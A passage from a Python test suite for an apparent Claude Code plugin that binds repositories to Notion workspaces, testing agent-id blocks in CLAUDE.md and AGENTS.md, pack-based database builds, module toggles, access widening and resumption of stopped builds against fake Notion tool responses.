        self.assertIn("It works on: Website (Projects).", self.summary(self.query()))

    def test_a_clone_with_no_block_takes_the_entities_from_the_row(self):
        """A repository with no block whose agent has a row (a second person's clone, a block deleted by hand): the lines are
        written from the row's relations, titles from the alias table or a fetch, and the update carries no relation."""
        project, client = new_id("6c01"), new_id("6c02")
        self.table("Projects", {project: "Website"})
        self.expand("--writes keep")
        out = self.query([(new_id("ab11"), self.row(Projects=json.dumps([self.link(project)]), Organizations=json.dumps([self.link(client)])))])
        self.assertIn("notion-fetch %s" % checks.normalize_id(client), out)  # absent from the alias table: one fetch gives its title
        out = self.yes(self.tool(COMPANY, "notion-fetch", {"id": client}, self.row_text(client, "Organizations", "Marlow Bakery")))
        update = self.update_in(out)
        for relation in ("Projects", "Organizations", "People", "Deals", "Concepts"):
            self.assertNotIn(relation, update)
        self.assertNotIn("Enabled", update)
        self.writes_the_row(out)
        self.assertIn("- Entity page (Projects): Website, %s" % self.link(project), self.claude_md())
        self.assertIn("- Entity page (Organizations): Marlow Bakery, %s" % self.link(client), self.claude_md())

    def test_the_templates_empty_slot_counts_as_no_lines(self):
        """The project template's empty slot (markers, no agent id) holds no entity: with a registry row for this agent, a plain run
        takes the row's entities and sends no relation back, so it unties nothing."""
        project = new_id("6c05")
        self.table("Projects", {project: "Website"})
        (self.project / "CLAUDE.md").write_text("@AGENTS.md\n", encoding="utf-8")
        (self.project / "AGENTS.md").write_text("# some-repo\n\n%s\n## Knowledge\n%s\n" % (workspace.MARK_START, workspace.MARK_END), encoding="utf-8")
        out = self.set_up(rows=[(new_id("ab13"), self.row(Projects=json.dumps([self.link(project)])))])
        self.assertNotIn("Projects", self.update_in(out))
        self.writes_the_row(out)
        self.assertIn("- Entity page (Projects): Website, %s" % self.link(project), (self.project / "AGENTS.md").read_text(encoding="utf-8"))

    def test_a_row_read_without_its_enabled_value_is_not_taken_as_disabled(self):
        self.lines()
        row = self.row()
        del row["Enabled"]
        out = self.set_up(rows=[(new_id("ab14"), row)])
        self.assertNotIn("is not Enabled", out)
        out = self.writes_the_row(out)
        self.assertIn("/abrain:connect reads the row into the binding", out)  # its Enabled unknown: the binding is not guessed
        self.assertNotIn(self.agent, session.load_bindings(self.binding_dir)[0][COMPANY]["agents"])

    # The file Claude Code reads, never a broken link.

    def test_a_symlinked_claude_md_keeps_its_link(self):
        (self.project / "AGENTS.md").write_text("# some-repo\n\nRules.\n", encoding="utf-8")
        os.symlink("AGENTS.md", str(self.project / "CLAUDE.md"))
        out = self.writes_the_row(self.set_up())
        self.assertTrue((self.project / "CLAUDE.md").is_symlink())
        self.assertIn("- Agent id %s." % self.agent, (self.project / "AGENTS.md").read_text(encoding="utf-8"))
        self.assertIn("To commit: AGENTS.md", out)

    def test_an_agents_md_claude_does_not_read_is_named(self):
        (self.project / "AGENTS.md").write_text("# some-repo\n", encoding="utf-8")
        (self.project / "CLAUDE.local.md").write_text("# mine\n", encoding="utf-8")
        out = self.writes_the_row(self.set_up())
        self.assertIn("- Agent id", (self.project / "AGENTS.md").read_text(encoding="utf-8"))
        self.assertIn("Claude does not read AGENTS.md", out)

    # No connection committed; the older block read; damaged markers left.

    def test_the_connection_is_found_not_committed(self):
        self.lines()
        out = self.typed("setup")  # no --connection: the binding of the lines' side
        self.assertNotIn("name the workspace this repository belongs to", out)
        self.assertNotIn("(connection", self.claude_md())

    def test_a_rerun_on_an_older_block_keeps_its_entities(self):
        page = self.link(new_id("6c03"))
        (self.project / "AGENTS.md").write_text(
            "# R\n%s\n## Knowledge\n- This repository belongs to the company workspace (connection %s).\n- Entity page (Projects): Website, %s\n"
            "- Agent id %s.\n%s\n" % (workspace.MARK_START, COMPANY, page, self.agent, workspace.MARK_END), encoding="utf-8")
        self.writes_the_row(self.set_up(rows=[(new_id("ab15"), self.row())]))
        text = (self.project / "AGENTS.md").read_text(encoding="utf-8")
        self.assertIn("- Entity page (Projects): Website, %s" % page, text)
        self.assertIn(workspace.FORMAT_COMMENT, text)
        self.assertNotIn("(connection", text)

    def test_damaged_markers_write_nothing(self):
        (self.project / "CLAUDE.md").write_text("# R\n- a rule\n%s\n" % workspace.MARK_END, encoding="utf-8")
        out = self.typed("setup")
        self.assertIn(workspace.DAMAGED, out)
        self.assertIn("Nothing was written", out)
        self.assertEqual((self.project / "CLAUDE.md").read_text(encoding="utf-8"), "# R\n- a rule\n%s\n" % workspace.MARK_END)

    def test_an_entity_of_the_other_workspace(self):
        """An entity of the other workspace is fetched through its own connection and gets one line with its side; the
        registry row, a page of this workspace, records only this workspace's entities, and no right goes over it."""
        self.personal = personal_binding()
        self.write_binding(self.personal)
        self.lines()
        dossier = new_id("6c04")
        self.expand("--writes projects --connection %s --entity %s" % (COMPANY, self.link(dossier)))
        self.query([(new_id("ab12"), self.row())])
        out = self.tool(PERSONAL, "notion-fetch", {"id": dossier}, self.row_text(dossier, "Dossiers", "Taxes", connection=PERSONAL))
        self.assertIn("Taxes: of the other workspace, a link only, with no right to write there.", self.summary(out))
        out = self.yes(out)
        self.assertNotIn(self.link(dossier), json.dumps(self.update_in(out)))
        self.assertNotIn("Taxes", json.dumps(self.update_in(out)))
        self.writes_the_row(out)
        self.assertIn("- Entity page (Dossiers, personal workspace): Taxes, %s" % self.link(dossier), self.claude_md())
        self.assertIn("kept: Taxes", self.typed("setup"))  # a re-run keeps it, with its side


class TestBuildWorkspace(CommandCase):
    def test_a_retired_module_is_not_built(self):
        out = self.typed("build-workspace", "--pack company --connection %s --modules crm,agent-memory,routines --dry-run" % COMPANY)
        self.assertIn("with the modules crm, through", out)

    def test_dry_run_shows_the_plan(self):
        out = self.typed("build-workspace", "--pack personal --connection %s --dry-run" % PERSONAL)
        self.assertIn("Dossiers (entity)", out)
        self.assertIn("Dry run", out)
        self.assertEqual(list(self.binding_dir.iterdir()), [])
        self.assertLess(len(out), runs.LIMIT + 200)

    def test_schema_marker_only_when_the_run_writes(self):
        self.hook("observe.py", {"hook_event_name": "UserPromptExpansion", "command_name": "abrain:build-workspace",
                                 "command_args": "--pack company --connection x --dry-run"})
        self.assertEqual(session.markers(self.session_id, self.env()), [])
        self.hook("observe.py", {"hook_event_name": "UserPromptExpansion", "command_name": "abrain:add-entity-type", "command_args": "Vendors"})
        self.assertEqual(session.markers(self.session_id, self.env()), [])
        self.hook("observe.py", {"hook_event_name": "UserPromptExpansion", "command_name": "abrain:module", "command_args": "crm on"})
        self.assertEqual(session.markers(self.session_id, self.env()), ["schema", "write"])  # and its writes pass the write-skill rule


class TestModuleAndEntityType(CommandCase):
    def setUp(self):
        super().setUp()
        self.write_binding(self.company)

    def test_module_off_dry_run_and_on(self):
        out = self.typed("module", "crm off --dry-run")
        self.assertIn("Nothing is deleted", out)
        self.assertIn("Deals", out)
        self.assertIn("Dry run", out)
        out = self.typed("module", "crm on")
        self.assertIn("Next: notion-get-self", out)

    def test_module_not_offered(self):
        self.write_binding(personal_binding(perimeter=PERIMETER))
        out = self.typed("module", "crm on --connection %s" % PERSONAL)
        self.assertIn("does not offer a module crm", out)

    def test_a_retired_module_is_named_as_such(self):
        """Packs 2.4.0 retired agent-memory and routines: /abrain:module names them retired, with why, and writes nothing."""
        for name in ("agent-memory", "routines"):
            with self.subTest(name):
                out = self.typed("module", "%s on" % name)
                self.assertIn("the company pack %s has retired the module %s (" % (PACKS["company"]["version"], name), out)
                self.assertIn("Nothing was written.", out)

    def test_add_entity_type_undeclared_shows_the_pack_change(self):
        out = self.typed("add-entity-type", "Vendors --apply")
        self.assertIn("does not declare Vendors", out)
        self.assertIn("- {name: Vendors, to: Vendors, meaning: about}", out)
        self.assertIn("nothing is created now", out)

    def test_add_entity_type_already_there(self):
        self.assertIn("already exists", self.typed("add-entity-type", "Concepts"))  # packs 3.0.0: Tools is emptied into Concepts

    def fetch_settings(self, connection, settings, page):
        return self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % connection,
                                        "tool_input": {"id": page}, "tool_response": settings_page(settings, page)})

    def test_module_off_rewrites_the_settings_only(self):
        page = self.company["pages"]["settings"]["page_id"]
        self.typed("module", "crm off")
        self.tool(COMPANY, "notion-get-self", {}, json.dumps({"workspace": {"id": WORKSPACE_ID, "name": "Example"}, "user": {"id": OWNER}}))
        out = self.fetch_settings(COMPANY, dict(settings_for(self.company), pack_version=PACKS["company"]["version"]), page)
        self.assertIn("replace_content", out)
        settings = notionread.parse_settings(out.split("with new_str:\n", 1)[1])
        self.assertNotIn("crm", settings["modules"])
        self.assertIn("Deals", settings["databases"])  # kept: nothing is deleted
        out = self.tool(COMPANY, "notion-update-page", {"page_id": page, "command": "replace_content", "new_str": "..."}, json.dumps({"status": "ok"}))
        self.assertIn("The settings page is written", out)

    WIKI_STATEMENTS = ("ADD COLUMN \"Status\" SELECT('Draft':default, 'To validate':default, 'Active':default, 'Archived':default); "
                       "ADD COLUMN \"Written by\" SELECT('Person':default, 'Agent':default, 'Import':default); ADD COLUMN \"Created\" CREATED_TIME; "
                       "ADD COLUMN \"Author\" PEOPLE; ADD COLUMN \"Agent\" RELATION('%s')")

    def wiki_statements(self):
        return self.WIKI_STATEMENTS % workspace.dashed(self.company["databases"]["Agents registry"]["data_source_id"])

    def test_add_entity_type_builds_what_the_pack_declares(self):
        """Concepts (packs 3.0.0, the Glossary renamed) is declared by the pack and absent from this workspace: the plan
        creates it and adds the relations that point at it (Terms, and Products and Tools re-pointed) to every record
        database and to Projects, read from their live schemas."""
        company = copy.deepcopy(self.company)
        concepts = company["databases"].pop("Concepts")
        self.write_binding(company)
        resolved = workspace.resolved_pack("company", company["modules"], PACKS)
        settings = settings_for(company)
        settings["parent_page_id"] = checks.normalize_id(new_id("9f9f"))
        settings["pack_version"] = PACKS["company"]["version"]
        out = self.typed("add-entity-type", "Concepts --apply")
        self.assertIn("Terms", out)
        self.tool(COMPANY, "notion-get-self", {}, json.dumps({"workspace": {"id": WORKSPACE_ID, "name": "Example"}, "user": {"id": OWNER}}))
        out = self.fetch_settings(COMPANY, settings, company["pages"]["settings"]["page_id"])
        self.assertIn("for its live schema", out)
        for name in workspace.build_order(resolved):
            if name == "Concepts":
                continue
            db = resolved["databases"][name]
            schema = {n: e for n, e in live_schema(db, company["databases"], company["pages"]).items()
                      if db["properties"][n].get("to") != "Concepts" and not str(db["properties"][n].get("inverse_of") or "").startswith("Concepts.")}
            ds = company["databases"][name]["data_source_id"]
            out = self.tool(COMPANY, "notion-fetch", {"id": "collection://%s" % ds}, fake_notion_mcp.data_source_text(ds, name, schema))
        self.assertIn("the parent page, so that the pack's databases a stopped build already made under it are adopted, not made twice", out)
        out = self.tool(COMPANY, "notion-fetch", {"id": new_id("9f9f")}, fake_notion_mcp.row_text(settings["parent_page_id"], {"title": "Home"}))
        self.assertIn('with title "Concepts"', out)
        args = create_args(out)
        created = self.stub("notion-create-database", args)
        concepts_ds = checks.normalize_id(created.split("collection://", 1)[1][:36])
        out = self.tool(COMPANY, "notion-create-database", args, created)
        seen = {}
        while "notion-update-data-source" in out and len(seen) < 30:
            name = out.split("notion-update-data-source through %s on " % COMPANY, 1)[1].split(" (data_source_id", 1)[0]  # the archive's name holds a bracket
            seen[name] = out.split("with the statements:\n", 1)[1].split("\n", 1)[0]
            ds = out.split("data_source_id collection://", 1)[1].split(")", 1)[0]
            out = self.tool(COMPANY, "notion-update-data-source", {"data_source_id": ds, "statements": seen[name]}, json.dumps({"status": "ok"}))
        self.assertIn("ADD COLUMN \"Terms\" RELATION('%s')" % workspace.dashed(concepts_ds), seen[ARCHIVE])
        self.assertIn("DUAL 'Terms'", seen["Concepts"])
        # Projects' Terms comes from Concepts' two-way relation; its own statements are Products and Tools, re-pointed at Concepts.
        self.assertIn("ADD COLUMN \"Products\" RELATION('%s', DUAL 'Project')" % workspace.dashed(concepts_ds), seen["Projects"])
        self.assertNotIn("Terms", seen["Projects"])
        self.assertIn("notion-create-view", out)
        concepts_db = notionread.parse_created_database(created)["database_id"]
        sources = {n: (e["database_id"], e["data_source_id"]) for n, e in company["databases"].items()}
        sources["Concepts"] = (concepts_db, concepts_ds)
        views = {}
        for _turn in range(3):  # the new database's views first, then the databases the settings page lists no view for
            out, read = self.answer_view_reads(COMPANY, out, sources)
            views.update(read)
            out = self.answer_icons(COMPANY, out, sources)
            if "replace_content" in out:
                break
        self.assertIn("Concepts", views)
        self.assertIn("replace_content", out)
        new_settings = notionread.parse_settings(out.split("with new_str:\n", 1)[1])
        self.assertEqual(new_settings["databases"]["Concepts"]["data_source_id"], concepts_ds)
        self.assertEqual(new_settings["databases"]["Concepts"]["view_ids"], views["Concepts"])
        self.assertNotEqual(concepts_ds, checks.normalize_id(concepts["data_source_id"]))


class TestOpen(CommandCase):
    def setUp(self):
        super().setUp()
        self.write_binding(self.company)

    def test_open_lists_without_apply(self):
        out = self.typed("open", "Website --estimates %s" % (self.project / "none.json"))
        self.assertIn("Shown only", out)
        project = new_id("6c6c")
        ds = self.company["databases"]["Projects"]["data_source_id"]
        text = ('<page url="https://app.notion.com/p/%s">\n<ancestor-path>\n<parent-data-source url="collection://%s" name="Projects"/>\n'
                '</ancestor-path>\n<properties>\n{"Name": "Website", "Access": ["%s"]}\n</properties>\n<content>\n</content>\n</page>') % (
                    project.replace("-", ""), ds, OWNER)
        self.assertIn("has the Access", self.tool(COMPANY, "notion-fetch", {"id": project}, json.dumps({"text": text})))
        mds = self.company["databases"][ARCHIVE]["data_source_id"]
        rows = [dict(memory(Projects=[project]), url="https://app.notion.com/p/%s" % new_id("4b4b").replace("-", "")),
                dict(memory(Projects=[project], Sensitive="Health"), url="https://app.notion.com/p/%s" % new_id("4b4c").replace("-", ""))]
        out = self.tool(COMPANY, "notion-query-data-sources", {"data": {"mode": "rows", "data_source_url": "collection://%s" % mds}},
                        json.dumps({"results": rows}))
        self.assertIn("1 to widen", out)
        self.assertIn("Sensitive Health", out)

    def test_a_page_of_rows_all_kept_is_not_queried_again(self):
        """The rows widened leave the query, the ones kept do not: a first hundred all kept would come back without end."""
        self.typed("open", "--entities People --apply")
        query = {"data": {"mode": "rows", "data_source_url": "collection://%s" % self.company["databases"]["People"]["data_source_id"], "limit": 100}}
        row = {"url": "https://app.notion.com/p/%s" % new_id("4b4e").replace("-", ""), "Name": "Ines Marlow", "Access": [OWNER]}
        said = {}
        for mark in ("None", "Health"):
            said[mark] = self.tool(COMPANY, "notion-query-data-sources", query, json.dumps({"results": [dict(row, Sensitive=mark)], "has_more": True}))
        self.assertIn("1 to widen", said["None"])
        self.assertIn("so the same query then gives more", said["None"])
        self.assertIn("0 to widen", said["Health"])
        self.assertNotIn("then gives more", said["Health"])
        self.assertIn("the same query would give them again: a narrower filter", said["Health"])

    def test_the_projects_own_sources_are_read_before_its_row_is_widened(self):
        project = new_id("6c6e")
        sources = {"data": {"mode": "rows", "data_source_url": "collection://%s" % self.company["databases"]["Sources"]["data_source_id"]}}
        source = {"url": "https://app.notion.com/p/%s" % new_id("4b4d").replace("-", ""), "Title": "Unpaid invoices", "Projects": [project], "Access": [OWNER]}
        for mark, told in (("Money and legal", "own row is kept: its sources hold « Unpaid invoices »"), ("None", "own row is to widen")):
            with self.subTest(mark):
                first = self.typed("open", "Website --apply")
                self.assertLess(first.index("Sources (collection"), first.index("Decisions (collection"))
                text = fake_notion_mcp.row_text(project, {"data_source_id": self.company["databases"]["Projects"]["data_source_id"], "database": "Projects",
                                                          "properties": {"Name": "Website", "Access": [OWNER]}})
                fetched = self.tool(COMPANY, "notion-fetch", {"id": project}, text)
                self.assertIn("The note on its Sources says whether it takes", fetched)
                out = self.tool(COMPANY, "notion-query-data-sources", sources, json.dumps({"results": [dict(source, Sensitive=mark)]}))
                self.assertIn(told, out)

    def test_open_reads_the_archive_under_the_name_an_older_binding_gives_it(self):
        """A binding written before the 2.1.0 packs names the archive Memory;
        /abrain:open still offers its rows."""
        databases = {n: d for n, d in self.company["databases"].items() if n not in (ARCHIVE, "Memory", "Memories")}
        old = dict(self.company, databases=dict(databases, Memory=self.company["databases"][ARCHIVE]))
        self.write_binding(old)
        self.typed("open", "Website --estimates %s" % (self.project / "none.json"))
        project = new_id("6c6c")
        ds = old["databases"]["Projects"]["data_source_id"]
        text = ('<page url="https://app.notion.com/p/%s">\n<ancestor-path>\n<parent-data-source url="collection://%s" name="Projects"/>\n'
                '</ancestor-path>\n<properties>\n{"Name": "Website", "Access": ["%s"]}\n</properties>\n<content>\n</content>\n</page>') % (
                    project.replace("-", ""), ds, OWNER)
        self.tool(COMPANY, "notion-fetch", {"id": project}, json.dumps({"text": text}))
        mds = old["databases"]["Memory"]["data_source_id"]
        rows = [dict(memory(Projects=[project]), url="https://app.notion.com/p/%s" % new_id("4b4b").replace("-", ""))]
        out = self.tool(COMPANY, "notion-query-data-sources", {"data": {"mode": "rows", "data_source_url": "collection://%s" % mds}},
                        json.dumps({"results": rows}))
        self.assertIn("1 to widen", out)

    def test_open_stops_on_a_project_in_the_trash(self):
        self.typed("open", "Website")
        project = new_id("6c6d")
        ds = self.company["databases"]["Projects"]["data_source_id"]
        text = fake_notion_mcp.row_text(project, {"data_source_id": ds, "database": "Projects",
                                                  "properties": {"Name": "Website", "Access": [OWNER]}, "deleted": True})
        out = self.tool(COMPANY, "notion-fetch", {"id": project}, text)
        self.assertIn("in the trash: nothing is widened", out)
        self.assertEqual(self.tool(COMPANY, "notion-fetch", {"id": project}, text), "")  # the run is closed

    def test_open_refuses_owner_only_projects_and_non_owners(self):
        self.assertNotIn("stay with its owner", self.typed("open", "Strategy"))  # the plugin names no project of its own
        self.write_binding(company_binding(perimeter=PERIMETER, owner_only_projects=["Strategy"]))
        self.assertIn("projects that stay with its owner", self.typed("open", "Strategy"))  # the workspace's own list, from its settings page
        self.write_binding(company_binding(bound_user_id=EMPLOYEE, perimeter=PERIMETER))
        self.assertIn("owner's act", self.typed("open", "Website"))


class TestAgentLinesAgainstOrigin(CommandCase):
    def test_lines_of_another_repository_give_no_scope(self):
        self.git_repo("git@github.com:example-org/fork.git")
        (self.project / "AGENTS.md").write_text(workspace.MARK_START + "\n- Agent id %s. Agent memory: on.\n" % AGENT_OK, encoding="utf-8")
        agent = session.agent_of(str(self.project))
        self.assertEqual(agent["agent_id"], session.agent_id_for("https://github.com/example-org/fork"))
        self.assertEqual(agent["mismatch"], AGENT_OK)
        self.assertNotIn("agent_memory", agent)  # an older line's « Agent memory: on. » is read as nothing (packs 2.4.0)

    def test_lines_in_a_folder_without_origin_are_unregistered(self):
        (self.project / "CLAUDE.md").write_text("- Agent id %s. Agent memory: on.\n" % AGENT_OK, encoding="utf-8")
        agent = session.agent_of(str(self.project))
        self.assertEqual(agent["agent_id"], session.UNREGISTERED_PREFIX + AGENT_OK)
        verdict = checks.check_tool_call("mcp__%s__notion-create-pages" % COMPANY, {
            "parent": {"data_source_id": self.company["databases"][ARCHIVE]["data_source_id"]},
            "pages": [{"properties": memory(Access=[COMPANY_GROUP])}]}, bindings(self.company), PACKS, {"agent_id": agent["agent_id"]})
        self.assertEqual(verdict.outcome, "deny")


if __name__ == "__main__":
    unittest.main()


# ---------------------------------------------------------------------------------------------
# A stopped run, the run's end, and the guard on everything the plans emit

class TestResumeAndClose(CommandCase):
    def start_build(self, session_id=None):
        if session_id:
            self.session_id = session_id
        parent = "9f9f0000-0000-0000-0000-0000000000aa"
        out = self.typed("build-workspace", '--pack personal --connection %s --parent %s --perimeter "%s"' % (PERSONAL, parent, PERIMETER))
        self.tool(PERSONAL, "notion-get-self", {}, json.dumps({"workspace": {"id": WORKSPACE_ID, "name": "Personal"}, "user": {"id": OWNER, "type": "person"}}))
        out = self.tool(PERSONAL, "notion-search", {"query": "abrain settings"}, json.dumps({"results": []}))
        self.assertIn("the parent page", out)
        # The parent page holds the databases this machine's run made (in its journal): none to adopt.
        book = runs.journal(PERSONAL, self.env())
        made = {e["data_source_id"]: {"name": e["name"], "database_id": e["database_id"], "parent_page_id": parent} for e in map(book.get, book.keys("created-"))}
        return self.tool(PERSONAL, "notion-fetch", {"id": parent}, fake_notion_mcp.row_text(
            parent, {"title": "Home", "content": ""}, children=fake_notion_mcp.child_databases(parent, made)))

    def test_a_stopped_build_continues_instead_of_doubling(self):
        out = self.start_build()
        made = []
        for _ in range(3):
            args = create_args(out)
            made.append(args["title"])
            out = self.tool(PERSONAL, "notion-create-database", args, self.stub("notion-create-database", args))
        # The build stops here; the admin types it again, in a new session.
        out = self.start_build(session_id="test-session-again")
        self.assertIn("(3 of 13 databases exist)", out)  # packs 3.0.0: the personal pack adds Decisions, Facts & Beliefs, Agent Memory
        self.assertNotIn(out.split('with title "', 1)[1].split('"', 1)[0], made)

    def test_a_page_created_in_the_background_stops_the_plan(self):
        self.start_build()
        parent = "9f9f0000-0000-0000-0000-0000000000aa"
        tool_input = {"parent": {"page_id": parent}, "pages": [{"properties": {"title": "Personal brand"}}], "allow_async": True}
        out = self.tool(PERSONAL, "notion-create-pages", tool_input, self.stub("notion-create-pages", tool_input))
        self.assertIn("ran in the background", out)
        self.assertNotIn("Next", out)
        self.assertIsNone(runs.journal(PERSONAL, self.env()).get("page-wiki"))
        # A synchronous result whose ids cannot be matched one to one with the pages sent stops it too.
        out = self.tool(PERSONAL, "notion-create-pages", dict(tool_input, allow_async=False), json.dumps({"status": "ok"}))
        self.assertIn("records nothing", out)
        self.assertIsNone(runs.journal(PERSONAL, self.env()).get("page-wiki"))

    def test_the_search_fails_closed(self):
        parent = new_id("9f9f")
        self.typed("build-workspace", '--pack personal --connection %s --parent %s' % (PERSONAL, parent))
        self.tool(PERSONAL, "notion-get-self", {}, json.dumps({"workspace": {"id": WORKSPACE_ID}, "user": {"id": OWNER}}))
        out = self.tool(PERSONAL, "notion-search", {"query": "abrain settings"}, "1 result: abrain settings (an unreadable listing)")
        self.assertIn("could not read its id", out)
        self.assertNotIn("notion-create-database", out)


    # -- Which structure a build and a connect act on

    SELF = json.dumps({"workspace": {"id": WORKSPACE_ID, "name": "A Person's Notion"}, "user": {"id": OWNER, "type": "person"}})

    def hit(self, page):
        return {"id": page, "title": "abrain settings", "type": "page", "url": "https://app.notion.com/p/" + page.replace("-", "")}

    def test_with_a_parent_the_build_completes_only_the_structure_naming_it(self):
        """Since packs 3.0.5 the settings page may sit in « Agents », beside the page --parent names, where
        a search narrowed to that page does not reach. So the build searches the whole workspace, a narrowed search is not
        read, and each settings page found is fetched until one names --parent as its parent page: one of another structure, or one
        naming no parent page, is left alone."""
        parent, elsewhere, theirs, blank, mine = new_id("9f9f"), new_id("9e9e"), new_id("5e5e"), new_id("5e5d"), new_id("5e5c")
        self.typed("build-workspace", '--pack company --connection %s --parent %s --perimeter "%s"' % (COMPANY, parent, PERIMETER))
        out = self.tool(COMPANY, "notion-get-self", {}, self.SELF)
        self.assertIn('"abrain settings" with no page_url', out)
        out = self.tool(COMPANY, "notion-search", {"query": "abrain settings", "page_url": parent}, json.dumps({"results": [self.hit(mine)]}))
        self.assertIn("narrowed to a page", out)
        self.assertNotIn("notion-fetch %s" % checks.normalize_id(mine), out)
        out = self.tool(COMPANY, "notion-search", {"query": "abrain settings"},
                        json.dumps({"results": [self.hit(theirs), self.hit(blank), self.hit(mine)]}))
        self.assertIn("3 page(s) titled", out)
        self.assertIn("notion-fetch %s" % checks.normalize_id(theirs), out)
        other = settings_for(dict(self.company, parent_page_id=checks.normalize_id(elsewhere)))
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                       "tool_input": {"id": theirs}, "tool_response": settings_page(other, theirs)})
        self.assertIn("built under another page", out)
        self.assertIn("left alone", out)
        self.assertIn("notion-fetch %s" % checks.normalize_id(blank), out)
        nameless = settings_for(self.company)
        nameless.pop("parent_page_id", None)
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                       "tool_input": {"id": blank}, "tool_response": settings_page(nameless, blank)})
        self.assertIn("names no parent page", out)  # a positive match only
        self.assertIn("notion-fetch %s" % checks.normalize_id(mine), out)
        here = settings_for(dict(self.company, parent_page_id=checks.normalize_id(parent)))
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                       "tool_input": {"id": mine}, "tool_response": settings_page(here, mine)})
        self.assertIn("Recorded: the present settings", out)

    def test_with_a_parent_and_no_settings_page_naming_it_the_build_starts_from_nothing(self):
        parent, elsewhere, theirs = new_id("9f9f"), new_id("9e9e"), new_id("5e5e")
        self.typed("build-workspace", '--pack company --connection %s --parent %s --perimeter "%s"' % (COMPANY, parent, PERIMETER))
        self.tool(COMPANY, "notion-get-self", {}, self.SELF)
        self.tool(COMPANY, "notion-search", {"query": "abrain settings"}, json.dumps({"results": [self.hit(theirs)]}))
        other = settings_for(dict(self.company, parent_page_id=checks.normalize_id(elsewhere)))
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                       "tool_input": {"id": theirs}, "tool_response": settings_page(other, theirs)})
        self.assertIn("the search found no other one, and may miss one: the pages of the structure say whether it is new", out)
        self.assertIn("notion-fetch %s, the parent page" % parent, out)   # read before anything is made
        self.assertNotIn("Recorded: the present settings", out)

    def test_with_a_parent_the_structure_under_it_is_completed(self):
        parent, mine = new_id("9f9f"), new_id("5e5e")
        self.typed("build-workspace", '--pack company --connection %s --parent %s --perimeter "%s"' % (COMPANY, parent, PERIMETER))
        self.tool(COMPANY, "notion-get-self", {}, self.SELF)
        self.tool(COMPANY, "notion-search", {"query": "abrain settings"}, json.dumps({"results": [self.hit(mine)]}))
        here = settings_for(dict(self.company, parent_page_id=checks.normalize_id(parent)))
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                       "tool_input": {"id": mine}, "tool_response": settings_page(here, mine)})
        self.assertIn("Recorded: the present settings", out)

    def test_without_a_parent_an_existing_structure_is_found_and_completed(self):
        """The update of a built workspace: the command typed with no --parent finds the one
        structure the workspace holds and goes on from its settings page."""
        mine = new_id("5e5e")
        out = self.typed("build-workspace", '--pack company --connection %s --perimeter "%s"' % (COMPANY, PERIMETER))
        self.assertNotIn("--parent names", out)
        out = self.tool(COMPANY, "notion-get-self", {}, self.SELF)
        self.assertIn("notion-search", out)
        self.assertNotIn("page_url", out)
        out = self.tool(COMPANY, "notion-search", {"query": "abrain settings"}, json.dumps({"results": [self.hit(mine)]}))
        self.assertIn("notion-fetch %s" % checks.normalize_id(mine), out)
        here = settings_for(dict(self.company, parent_page_id=checks.normalize_id(new_id("9f9f"))))
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                       "tool_input": {"id": mine}, "tool_response": settings_page(here, mine)})
        self.assertIn("Recorded: the present settings, %d databases" % len(here["databases"]), out)
        self.assertNotIn("notion-create-database", out)                    # completed, not built a second time

    def test_without_a_parent_two_structures_or_none_stop_the_build(self):
        self.typed("build-workspace", '--pack company --connection %s --perimeter "%s"' % (COMPANY, PERIMETER))
        self.tool(COMPANY, "notion-get-self", {}, self.SELF)
        out = self.tool(COMPANY, "notion-search", {"query": "abrain settings"},
                        json.dumps({"results": [self.hit(new_id("5e5e")), self.hit(new_id("5e5f"))]}))
        self.assertIn("2 structures", out)
        self.assertIn("--parent", out)
        self.assertNotIn("Next:", out)
        self.session_id = "test-session-none"
        self.typed("build-workspace", '--pack company --connection %s --perimeter "%s"' % (COMPANY, PERIMETER))
        self.tool(COMPANY, "notion-get-self", {}, self.SELF)
        out = self.tool(COMPANY, "notion-search", {"query": "abrain settings"}, json.dumps({"results": []}))
        self.assertIn("no --parent says where to build", out)
        self.assertNotIn("Next:", out)

    def test_the_wiki_is_named_after_the_company_never_after_the_notion_workspace(self):
        """The Notion workspace's name may be a person's."""
        named = {"plan": {"pack": "company", "company": "Harbor Studio", "perimeter": "anything"}, "self": {"workspace_name": "A Person's Notion"}}
        self.assertEqual(runs._wiki_title(named), "Harbor Studio wiki")
        for perimeter, title in (("Harbor Studio, a four-person web agency: client work and sales", "Harbor Studio wiki"),
                                 ("Example Corp: everything about its clients", "Example Corp wiki"),
                                 ("a company workspace: client work, offer, sales", "Company wiki"),
                                 ("Everything this agency knows about its clients and how it works with them, by project", "Company wiki"),
                                 ("", "Company wiki")):
            state = {"plan": {"pack": "company", "perimeter": perimeter}, "self": {"workspace_name": "A Person's Notion"}}
            self.assertEqual(runs._wiki_title(state), title, perimeter)
        self.assertEqual(runs._wiki_title({"plan": {"pack": "personal"}, "self": {}}), "Personal brand")
        _opts, errors = runs.parse_args("build-workspace", '--pack company --connection x --parent p --company "Harbor Studio"')
        self.assertEqual(errors, [])

    def test_the_wiki_act_is_left_only_where_the_pack_has_a_wiki_page(self):
        """« Turn into wiki » is said only when the build makes a wiki page: its module on, in the packs that have one."""
        packs = checks.load_packs()
        for pack, modules, said in (("company", ["crm", "content", "wiki"], True), ("company", ["crm", "content"], False), ("personal", ["content"], False)):
            with self.subTest(pack=pack, modules=modules):
                acts = runs._brief_acts(workspace.resolved_pack(pack, modules, packs), [])
                self.assertEqual(any("Turn into wiki" in act for act in acts), said)

    def test_the_next_prompt_closes_the_run(self):
        self.write_binding(self.company)
        self.typed("open", "Website")
        project = new_id("6c6c")
        ds = self.company["databases"]["Projects"]["data_source_id"]
        text = ('<page url="https://app.notion.com/p/%s">\n<ancestor-path>\n<parent-data-source url="collection://%s" name="Projects"/>\n'
                '</ancestor-path>\n<properties>\n{"Name": "Website", "Access": ["%s"]}\n</properties>\n<content>\n</content>\n</page>') % (
                    project.replace("-", ""), ds, OWNER)
